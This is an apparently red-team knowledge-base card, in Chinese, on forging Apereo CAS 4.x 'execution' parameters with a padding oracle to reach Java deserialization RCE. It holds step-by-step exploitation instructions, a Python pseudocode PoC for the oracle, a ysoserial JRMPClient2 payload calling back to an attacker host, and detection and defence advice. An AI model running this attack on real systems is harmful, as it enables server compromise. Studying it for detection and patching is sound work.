---
id: web-java-component-apereo-cas4-execution-padding-oracle-version-forgery
title: Apereo CAS 4.x execution 版本指纹与 padding oracle 伪造：未知 Encryption 密钥时逐块构造任意序列化 payload 触发 readObject
type: scenario
domain: web
path: web/java/component
technique: apereo-cas4-execution-cbc-padding-oracle-version-fingerprint-forgery
tags:
- java
- apereo-cas
- deserialization
- padding-oracle
- aes-cbc
- version-fingerprint
- jrmp
- rce
cve: []
severity: critical
confidence: high
affected_versions: Apereo CAS ≤4.1.6（旧加密格式）；Apereo CAS 4.1.7~4.2.x（JWS HS512 签名格式）
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1004
  verified_at: '2026-11-22T03:41:16+08:00'
  notes: 已对照原文核对：00 00 00 22 00 00 00 10 旧格式头与 JWS 指纹、4.1.6 及之前 vs 4.1.7~4.2.x 两段区间、padding oracle 逐块伪造、JRMPClient2 短 payload 约 7 组 vs cc 链约 114 组均与原文一致；affected_versions 初稿已与原文两段区间一致，未改动；卡内 PoC 为伪代码骨架，原文为实际 Python2 脚本，未在真实目标复测。
url: /docs/web/java/component/web-java-component-apereo-cas4-execution-padding-oracle-version-forgery/
draft: false
kb_aliases:
- CAS execution padding oracle
- Apereo CAS 4.x execution 伪造
- CAS 4.1.6 execution 格式
- CAS execution 版本指纹
- CAS4.x-execution-rce
---

## 一句话结论

Apereo CAS 4.x 把登录流程的 `execution` 参数当作客户端状态：服务端 Base64 解码、AES 解密/解压后直接 `readObject`。当 `execution` 采用「uuid + Base64(header + AES128-CBC 密文)」的旧格式（约 4.1.6 及之前）且加密密钥不是默认值时，可以在不知道密钥的情况下，利用服务端对错误填充的差异化响应做 **padding oracle 攻击**，逐块伪造任意明文对应的密文，把 ysoserial 生成的序列化对象（或更短的 JRMPClient2 远程引用）加密成合法 `execution` 提交，实现反序列化 RCE；4.1.7~4.2.x 改为 JWS HS512 签名格式，必须先拿到签名密钥（默认/泄露），padding oracle 只解决加密部分。

## 原理

- **版本指纹**：旧版（≤4.1.6）的 `execution` 为 `uuid + b64(header + body)`，`header = \x00\x00\x00\x22\x00\x00\x00\x10 + iv(16B) + \x00\x00\x00\x06 + "aes128"`，`body = AES128_CBC(key, iv, gzip(Java 序列化数据))`；因此将 `execution` 的 uuid 之后部分 Base64 解码，字节流以 `00 00 00 22 00 00 00 10` 开头即为旧格式。4.1.7~4.2.x 的 `execution` 为 `uuid + b64(JWS)`，其中 JWS 的 payload 是 `b64(AES128_CBC(key, iv + gzip(序列化数据)))`；两次 Base64 解码后得到的是 `header.body.sign` 的 JWS 文本而不是二进制头，可据此区分版本。
- **padding oracle 为什么成立**：CBC 解密后要校验 PKCS#7 填充，服务端对「填充合法但后续解析失败」与「填充非法」的响应（状态码/错误页）不同，就形成了一个每块最多 256 次请求的填充预言机。利用方式与经典 CBC padding oracle 相同：先逐字节恢复某块密文对应的中间值 `D(C_i)`，再构造前一块（或 IV）为 `D(C_i) XOR 目标明文`，即可让服务端解密出任意期望的明文块。旧格式的 IV 随密文一起由客户端提供（明文放在 header 中），所以不需要密钥，只需要能反复提交 `execution` 并观察响应差异。
- **为什么最终能 RCE**：`execution` 解密、GZIP 解压后的字节被交给 `ObjectInputStream.readObject()`；攻击者只要能造出合法密文，就等价于获得任意 Java 反序列化入口，使用 classpath 中可用的 gadget 链即可执行命令。CAS 4.1.x 常带 commons-collections 等依赖。
- **payload 长度决定可行性**：整条 CommonsCollections 链压缩后往往要 padding 上百个分组（约 114 组），两小时重启一次的赛题环境几乎跑不完；改用 `JRMPClient2` 这类极短 payload（只含一个指向攻击者 JRMP 服务的远程引用，gadget 在返回的 JRMP 响应里再触发，如 JDK7u21），只需约 7 组，多线程下十几到二十分钟即可完成伪造，这是该攻击实用化的关键优化。
- **4.1.7+ 的边界**：新版密文外面套了 HS512 的 JWS 签名，签名密钥不随请求提供；padding oracle 无法凭空产生合法签名，因此这条路线只对旧格式（无签名）成立。新版只有在拿到默认/泄露的 `jws_key` 后才能重新加密并签名。

## 触发条件

- 目标为 Apereo CAS 4.x，登录接口（如 `/cas/login`）可达并能提交 `execution` 参数。
- `execution` 为旧格式（Base64 解码以 `00 00 00 22 00 00 00 10` 开头），即约 4.1.6 及之前；且目标密钥不是该版本公开工具内置的默认密钥（否则直接加密即可，无需 padding oracle）。
- 服务端对填充错误与后续解析错误返回可区分的响应（状态码不同，如 200 与非 200），且没有请求频率限制到不可完成约 7~114 个分组 × 每块数百次请求的量级。
- 目标 classpath 存在可用 gadget，或可出网并使用 JRMPClient（配合 JDK7u21 等 JRMP 端 gadget）。
- 未部署 JEP 290 反序列化过滤器。

## 利用步骤

1. 抓取一次正常登录请求，取 `execution` 值，去掉 uuid 前缀后 Base64 解码，按首字节判断版本格式；记录下 `header` 中的原始 IV 与 `body` 密文。
2. 准备期望的序列化 payload：可出网时用 `ysoserial JRMPClient2 attacker_ip:port`（最短）；不能出网时用目标 classpath 可用的 gadget 链。
3. GZIP 压缩 payload，按 16 字节分组（PKCS#7 补齐），从最后一组开始逐块执行 padding oracle：对每个待恢复块，穷举前一块（初始为原 IV）的最后一个字节，提交 `uuid + b64(header + body_before + fake_block + target_block)`，以响应状态码 200 判定填充正确，恢复中间值后再处理前一个字节/块。
4. 用恢复出的中间值与期望明文异或，得到伪造的前一块；逐块向前推进，最终把所有块替换为期望明文对应的密文，并保留原 `header` 的 `aes128` 标识。
5. 将伪造后的完整 `execution`（uuid 可用原值或新 UUID）提交到登录 POST；服务端解密、解压后 `readObject`，触发 JRMPClient 反连或本地 gadget 执行。
6. 出网 JRMP 场景下，在攻击机启动 JRMP listener 并返回 JDK7u21 等 gadget 响应完成命令执行；若同一端口第二次 JRMP 请求明显变慢，可准备多个端口/监听交替使用。随后按拿到的主机权限读取配置、连接串等继续利用。

## PoC

核心流程（Python 3 伪代码，基于公开利用思路）：

```python
import uuid, zlib, base64, requests
from Crypto.Cipher import AES

BS = 16
def pad(b): return b + bytes([BS - len(b) % BS]) * (BS - len(b) % BS)
def gz(b):
    c = zlib.compressobj(9, zlib.DEFLATED, zlib.MAX_WBITS | 16)
    return c.compress(b) + c.flush()

def oracle(execution):
    r = requests.post(URL, data={"execution": execution, "username": "a",
                                 "password": "a", "_eventId": "submit"},
                      allow_redirects=False)
    return r.status_code == 200          # 填充合法与非法响应不同

def decrypt_block(prev, block):
    inter = bytearray(16)
    for i in range(15, -1, -1):
        for guess in range(256):
            fake = bytearray(16)
            for k in range(i + 1, 16):
                fake[k] = inter[k] ^ (17 - i)
            fake[i] = guess
            if oracle(HEADER_PREFIX + bytes(fake) + block):
                inter[i] = guess ^ (16 - i)
                break
    return bytes(inter)

# target_plain 为 pad(gz(ysoserial JRMPClient2 payload)) 的所有 16B 块
# 从最后一组开始，逐块恢复中间值并生成对应密文块，最终拼出伪造 execution
```

旧格式 `execution` 结构：

```text
execution = uuid + b64( "\x00\x00\x00\x22\x00\x00\x00\x10" + iv + "\x00\x00\x00\x06aes128"
                        + AES128_CBC( key, iv, gzip(serialized) ) )
# 判版本：b64decode(execution 去掉 uuid_) 以 00 00 00 22 00 00 00 10 开头 => ≤4.1.6 旧格式
# 4.1.7~4.2.x：两次 b64decode 后为 JWS 文本 header.body.sign
```

说明：实际请求需带完整登录表单字段（`lt`、`_eventId` 等）并复用会话；公开工具 `cas4.x-execution-rce` 已实现该流程（不出网回显、旧版默认密钥、旧版非默认密钥 padding oracle、高版本已知密钥四种模式）。未在真实目标复测。

## 变体与关联

- 已知/默认密钥直接加密：见 [[web-java-component-apereo-cas41-execution-encryptedtranscoder-deserialization-echo]]，该卡走 EncryptedTranscoder 的 encode/默认密钥与回显改造；本卡解决的是同一 sink 在**密钥未知且为旧格式**时的伪造问题，触发条件与 PoC 明显不同。
- CAS 5.x 的 execution 是 Spring Web Flow 客户端状态，签名+AES 双密钥；通过 heapdump 泄露密钥后伪造，见 [[web-java-component-apereo-cas-heapdump-flow-execution-key-forgery]]。
- padding oracle 通用手法可参考 [[web-java-framework-shiro-721-padding-oracle]]（Shiro rememberMe）等同类型卡；核心条件都是 CBC 加密 + 无完整性校验（或完整性密钥未知但填充错误可区分）。
- 缩短 payload 的思路可推广到其他长度敏感的 oracle 攻击：优先使用远程引用/短链，把需要逐块构造的数据量压到最小。

## 检测与防御

- **修复**：升级 CAS 到不再对客户端 `execution` 做不安全反序列化的版本；对 Web Flow 状态启用 JWS 等完整性保护并轮换密钥，禁止使用公开默认密钥。
- **防护**：部署 JEP 290 `jdk.serialFilter` 白名单；统一服务端对解密/填充错误的响应（状态码、页面、耗时），消除 oracle；对登录接口做速率限制与异常 `execution` 检测。
- **检测**：同一会话在短时间内对 `/login` 提交大量结构相同、仅个别字节变化的 `execution`（每块数百次请求的特征）；`execution` Base64 解码后出现 `00 00 00 22 00 00 00 10` 头但会话/来源异常；CAS 进程发起异常 JRMP/RMI 出站连接，或启动子进程；响应中夹带命令输出。
- **加固**：CAS 最小权限运行；出站流量限制（可降低 JRMP 反连成功率和数据外带，但不能阻止本地 gadget 执行）；WAF 对超长且高熵的 `execution` 做告警。
